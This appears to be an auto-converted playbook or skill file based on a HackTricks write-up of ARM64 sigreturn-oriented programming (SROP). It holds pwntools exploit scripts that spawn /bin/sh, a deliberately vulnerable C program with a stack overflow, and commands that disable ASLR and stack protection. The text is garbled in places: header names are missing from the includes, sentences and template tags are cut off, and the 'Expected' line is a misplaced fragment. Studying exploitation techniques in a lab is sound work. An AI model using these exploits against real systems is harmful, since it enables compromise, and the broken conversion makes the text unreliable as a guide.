---
id: challenge-srop-arm64-87821c
name: SROP - ARM64
description: This example is creating the vulnerable binary and exploiting it. The binary reads into the stack and then calls sigreturn:
category: pwn
triggers: [srop - arm64, mitigations, unknown, srop, arm64]
tools: [python, pwntools]
artifacts: [.so]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-33a2ef42ce76
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# SROP - ARM64

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-33a2ef42ce76.json` (`TECH-F8741337A711681A`)
**Source validation:** `imported`

## When to use

- SROP - ARM64
- mitigations
- Unknown

## Steps

### 1. Pwntools example

This example is creating the vulnerable binary and exploiting it. The binary reads into the stack and then calls sigreturn:

```python
from pwn import *

binsh = "/bin/sh"
context.clear()
context.arch = "arm64"

asm = ''
asm += 'sub sp, sp, 0x1000\n'
asm += shellcraft.read(constants.STDIN_FILENO, 'sp', 1024) #Read into the stack
asm += shellcraft.sigreturn() # Call sigreturn
asm += 'syscall: \n' #Easy symbol to use in the exploit
asm += shellcraft.syscall()
asm += 'binsh: .asciz "%s"' % binsh #To have the "/bin/sh" string in memory
binary = ELF.from_assembly(asm)

frame = SigreturnFrame()
frame.x8 = constants.SYS_execve
frame.x0 = binary.symbols['binsh']
frame.x1 = 0x00
frame.x2 = 0x00
frame.pc = binary.symbols['syscall']

p = process(binary.path)
p.send(bytes(frame))
p.interactive()
```

### 2. Code

Compile it with:

```bash
#include 
#include 
#include 

void do_stuff(int do_arg){
    if (do_arg == 1)
        __asm__("mov x8, 0x8b; svc 0;");
    return;
}

char* vulnerable_function() {
    char buffer[64];
    read(STDIN_FILENO, buffer, 0x1000); // <-- bof vulnerability

    return buffer;
}

char* gen_stack() {
    char use_stack[0x2000];
    strcpy(use_stack, "Hello, world!");
    char* b = vulnerable_function();
    return use_stack;
}

int main(int argc, char **argv) {
    char* b = gen_stack();
    do_stuff(2);
    return 0;
}
```

### 3. Code (command 2)

Compile it with:

```bash
clang -o srop srop.c -fno-stack-protector
echo 0 | sudo tee /proc/sys/kernel/randomize_va_space  # Disable ASLR
```

### 4. Exploit

In the section vdso it's possible to find a call to sigreturn in the offset 0x7b0: Therefore, if leaked, it's possible to use this address to access a sigreturn if the binary isn't loading it: For more info about vdso check: {% content-ref url="../ret2vdso.md" %} ret2vdso.md {% endcontent-ref %} And to bypass the address of /bin/sh you could create several env variables pointing to it, for more info: {% content-ref url="../../common-binary-protections-and-bypasses/aslr/" %} aslr {% endcontent-re

```python
from pwn import *

p = process('./srop')
elf = context.binary = ELF('./srop')
libc = ELF("/usr/lib/aarch64-linux-gnu/libc.so.6")
libc.address = 0x0000fffff7df0000 # ASLR disabled
binsh = next(libc.search(b"/bin/sh")) 

stack_offset = 72

sigreturn = 0x00000000004006e0 # Call to sig
svc_call = 0x00000000004006e4  # svc	#0x0

frame = SigreturnFrame()
frame.x8 = 0xdd            # syscall number for execve
frame.x0 = binsh
frame.x1 = 0x00             # NULL
frame.x2 = 0x00             # NULL
frame.pc = svc_call

payload = b'A' * stack_offset
payload += p64(sigreturn)
payload += bytes(frame)

p.sendline(payload)
p.interactive()
```

**Expected:** return in the offset 0x7b0: Therefore, if leaked, it's possible to use this address to access a sigreturn if the binary isn't loading it: For more info about vdso check: {% content-ref url=".

## Placeholders to review

`STDIN_FILENO`, `ASLR`, `NULL`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
